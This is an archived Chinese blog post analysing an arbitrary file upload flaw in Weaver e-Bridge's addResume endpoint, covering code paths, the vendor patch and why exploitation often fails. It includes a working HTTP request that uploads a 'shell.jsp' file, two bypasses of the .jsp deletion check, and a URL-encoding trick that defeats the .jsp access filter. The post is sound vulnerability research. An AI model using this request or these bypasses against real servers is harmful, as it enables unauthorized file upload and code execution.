---
title: 泛微云桥e-Bridge addResume 任意文件上传漏洞分析
author: Bmth
blog_name: Bmth's blog
blog_url: http://www.bmth666.cn/
source_url: http://www.bmth666.cn/2024/08/17/%E6%B3%9B%E5%BE%AE%E4%BA%91%E6%A1%A5e-Bridge-addResume-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90
published_at: '2024-08-17'
archived_at: '2026-12-29'
category: 04-vuln-research
tags: []
summary: 谁翻乐府凄凉曲？风也萧萧，雨也萧萧，瘦尽灯花又一宵。不知何事萦怀抱，醒也无聊，醉也无聊，梦也何曾到谢桥。 环境搭建官方：https://wx.weaver.com.cn/download下载：https://wxdownload.e-cology.com.cn/ebridge/ebridge_install_win64...
license: 版权归原作者所有
content_hash: sha256:0faed3f8b092724ad3dafce3a570565c867eb7977a697f3e1f57952e25b347ca
---

> **原文标题**：泛微云桥e-Bridge addResume 任意文件上传漏洞分析
> **作者 / 博客**：Bmth（[Bmth's blog](http://www.bmth666.cn/)）
> **原文链接**：<http://www.bmth666.cn/2024/08/17/%E6%B3%9B%E5%BE%AE%E4%BA%91%E6%A1%A5e-Bridge-addResume-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90>
> **发布日期**：2024-08-17 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

谁翻乐府凄凉曲？风也萧萧，雨也萧萧，瘦尽灯花又一宵。
不知何事萦怀抱，醒也无聊，醉也无聊，梦也何曾到谢桥。

## 环境搭建

官方：<https://wx.weaver.com.cn/download>
下载：<https://wxdownload.e-cology.com.cn/ebridge/ebridge_install_win64_server2008R2_20200819.zip>

根据日志可以下载到 2023-08-21 补丁：<https://wxdownload.e-cology.com.cn/ebridge/ebridge_patch_20230821.zip>

1、右键点击 install64.bat 以管理员身份运行进行程序安装
2、安装完成之后 访问
http://服务器IP:8088
3、登陆系统 sysadmin/1

![](./images/01.webp)

## 漏洞分析

### addResume文件上传

看到`weaver.weixin.app.recruit.controller.ResumeController#addResume`

![](./images/02.webp)

调用 getWxBaseFile 方法进行文件上传
`weaver.weixin.core.controller.BaseController#getWxBaseFile`

![](./images/03.webp)

先看一下`_filePath`的生成
`weaver.weixin.base.file.FileUploadTools#getRandomFilePath`

```java
public static String getRandomFilePath() {
    return initFilePath();
}
public static String initFilePath() {
    return initFilePath("");
}
public static String initFilePath(String prePath) {
    StringBuffer sb = new StringBuffer();
    if (GCONST.getFileRootPath() != null && !"".equals(GCONST.getFileRootPath())) {
        sb.append(GCONST.getFileRootPath());
    } else {
        sb.append(PathKit.getWebRootPath() + File.separator + "upload");
    }

    if (StrKit.notBlank(prePath)) {
        sb.append(File.separator + prePath + File.separator + sdf.format(new Date()));
    } else {
        sb.append(File.separator + sdf.format(new Date()));
    }

    sb.append(File.separator + getUpEng());
    return sb.toString();
}

public static String getUpEng() {
    Random r = new Random();
    char c = (char)(r.nextInt(26) + 65);
    char b = (char)(r.nextInt(26) + 65);
    return String.valueOf(c) + String.valueOf(b);
}
```

很明显文件路径是日期加上随机两位大写字母

接下来调用到 JFinal 的文件上传getFile方法

```
at com.jfinal.core.Controller.getFile
at com.jfinal.core.Controller.getFiles
at com.jfinal.upload.MultipartRequest.<init>
at com.jfinal.upload.MultipartRequest.wrapMultipartRequest
```

![](./images/04.webp)

生成文件路径，然后调用`com.oreilly.servlet.MultipartRequest#MultipartRequest`

如果存在文件上传操作，则会直接writeTo写文件

![](./images/05.webp)

但是在后续的处理中执行了isSafeFile

```java
if (this.isSafeFile(uploadFile)) {
    this.uploadFiles.add(uploadFile);
}
private boolean isSafeFile(UploadFile uploadFile) {
    if (uploadFile.getFileName().toLowerCase().endsWith(".jsp")) {
        uploadFile.getFile().delete();
        return false;
    } else {
        return true;
    }
}
```

如果后缀为.jsp，则会删除文件

而在泛微云桥中，重写了该方法`\WEB-INF\classes\com\jfinal\upload\MultipartRequest.class`

![](./images/06.webp)

如果后缀存在.jsp，则会删除该文件

### 逻辑缺陷绕过

姿势一：
该框架存在一个历史漏洞：<https://github.com/jfinal/jfinal/issues/171>

如果在文件写入之后、触发 isSafeFile 之前发生异常，那么文件就会被保留下来

```
POST /wxclient/app/recruit/resume/addResume HTTP/1.1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/99.0.4844.74 Safari/537.36
Accept: */*
Host: 192.168.111.138:8088
Accept-Encoding: gzip, deflate
Connection: close
Content-Type: multipart/form-data; boundary=--------------------------439073446803390067215790
Content-Length: 352

----------------------------439073446803390067215790
Content-Disposition: form-data; name="file"; filename="shell.jsp"
Content-Type: application/octet-stream

<%out.println("test");%>
----------------------------439073446803390067215790
Content-Disposition: form-data: name="test"

test
----------------------------439073446803390067215790--
```

![](./images/07.webp)

第二个from-data产生异常即可

姿势二：
文件名是从`this.multipartRequest.getFilesystemName(name);`中获取到的，参数name为文件上传请求的name值

![](./images/08.webp)

而 this.files 是用来存储文件上传的键值对的，假如我们上传两个键值一样的文件，那么我们第二个请求的key值就会覆盖掉之前的key值

![](./images/09.webp)

成功上传

![](./images/10.webp)

## 漏洞利用

在访问我们的jsp文件时，发现直接302跳转：`Location: /wxapi/erropage?errcode=-15`

看到 web.xml 全局配置

```xml
<filter>
	<filter-name>jfinal</filter-name>
	<filter-class>com.jfinal.core.JFinalFilter</filter-class>
	<init-param>
		<param-name>configClass</param-name>
		<param-value>weaver.weixin.core.WxJFinalConfig</param-value>
	</init-param>
</filter>

<filter-mapping>
	<filter-name>jfinal</filter-name>
	<url-pattern>/*</url-pattern>
</filter-mapping>
```

`weaver.weixin.core.WxJFinalConfig#configHandler`

![](./images/11.webp)

`weaver.weixin.outsys.api.OutSysProxyHandler#loadProxys`

![](./images/12.webp)

读取`WEB-INF\proxy.xml`中的配置并加载，注意到

```xml
<view>
    <pattern>*.jsp</pattern>
    <pattern>/weaver/*</pattern>
    <pattern>/mobile/plugin/*</pattern>
    <pattern>/mobilemode/*</pattern>
</view>
```

代码方面的处理

```java
List<Node> list7 = document.selectNodes("/proxy/includes/view/pattern");
Iterator<Node> it7 = list7.iterator();
while (it7.hasNext()) {
    Node element7 = it7.next();
    String pattern7 = element7.getText();
    if (StringUtils.isNotEmpty(pattern7)) {
        view.add(pattern7);
    }
}
proxys.put(WxConsts.BUTTON_VIEW, view);
```

看到 isLocalRequestURL 方法

![](./images/13.webp)

进行正则匹配，如果匹配到对应的字符串，则直接返回false，这就是为什么不能直接访问.jsp

细心发现匹配的是`request.getRequestURI()`，我们可以直接URL编码绕过
参考：[getRequestURI 导致的安全问题](https://www.cnblogs.com/depycode/p/16124191.html)

![](./images/14.webp)

### 实战（鸡肋）

这里就要问了，为什么实战不管什么版本都无法复现呢，我们来看一下

后台的基础参数设置中

![](./images/15.webp)

如果设置了**云桥系统文件存放路径**，那么在 initFilePath 的时候

```java
public static String initFilePath(String prePath) {
    StringBuffer sb = new StringBuffer();
    if (GCONST.getFileRootPath() != null && !"".equals(GCONST.getFileRootPath())) {
        sb.append(GCONST.getFileRootPath());
    } else {
        sb.append(PathKit.getWebRootPath() + File.separator + "upload");
    }

    if (StrKit.notBlank(prePath)) {
        sb.append(File.separator + prePath + File.separator + sdf.format(new Date()));
    } else {
        sb.append(File.separator + sdf.format(new Date()));
    }

    sb.append(File.separator + getUpEng());
    return sb.toString();
}
```

就会走入if条件内，文件路径为我们设置的存放路径，而默认推荐的路径为：

```
C:\Users\bmth\Downloads\ebridge_install_win64_server2008R2_20200819\ebridge\file
```

不在web目录下！！！

## 漏洞修复

下载补丁：<https://wxdownload.e-cology.com.cn/ebridge/ebridge_patch_20231116.zip>

发现删除了该方法

![](./images/16.webp)

参考：
[浅谈JFinal请求解析过程](https://forum.butian.net/share/2269)
